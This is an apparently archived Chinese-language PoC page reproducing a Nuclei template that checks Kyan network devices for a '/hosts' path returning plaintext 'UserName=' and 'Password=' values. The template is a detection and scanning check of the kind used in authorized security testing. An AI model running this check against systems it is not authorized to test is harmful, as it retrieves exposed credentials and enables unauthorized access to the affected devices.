---
title: 'kyan-credential-exposure: Kyan Credential - Exposure'
cve: ''
severity: 中危
type: ''
vendor: ''
product: kyan
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/kyan-credential-exposure.yaml
biupoc_url: https://poc.biu.life/ti/oxuZ2fuKe0IsBLSsBSbAqmO2r81W0duQqqsGE7YvHeUdGHebiidx_-3DHFvUx9dYNSN9CPnJgFhZg5gYU4A
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/kyan-credential-exposure.yaml
- https://s4e.io/tools/kyan-exposure-scanner
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
---

# kyan-credential-exposure: Kyan Credential - Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oxuZ2fuKe0IsBLSsBSbAqmO2r81W0duQqqsGE7YvHeUdGHebiidx_-3DHFvUx9dYNSN9CPnJgFhZg5gYU4A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：kyan
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Kyan Network login panel was detected. Password and other credential theft is possible via accessing this panel.

## PoC

```yaml
id: kyan-credential-exposure

info:
  name: Kyan Credential - Exposure
  author: pikpikcu
  severity: medium
  description: Kyan Network login panel was detected. Password and other credential theft is possible via accessing this panel.
  reference:
    - https://mp.weixin.qq.com/s/6phWjDrGG0pCpGuCdLusIg
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N
    cvss-score: 5.3
    cwe-id: CWE-200
  metadata:
    max-request: 1
  tags: kyan,exposure,config,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/hosts"

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "UserName="
          - "Password="
        condition: and

      - type: word
        part: header
        words:
          - "text/plain"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100dd5fe833bf87c2405d2b9ad3aa7ebfec6ddcc18d31b70fa8778e1440db5b97d3022100b2900da75a12d05f73622aa5aae357843b9b6be722f76e321bae38c73645e210:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_kyan-credential-exposure-kyan-credential-exposure.yaml`](../../pocs/2025/2025_kyan-credential-exposure-kyan-credential-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/kyan-credential-exposure.yaml
- https://s4e.io/tools/kyan-exposure-scanner
- https://github.com/SleepingBag945/dddd/blob/main/Update.md
- https://github.com/SleepingBag945/dddd/releases
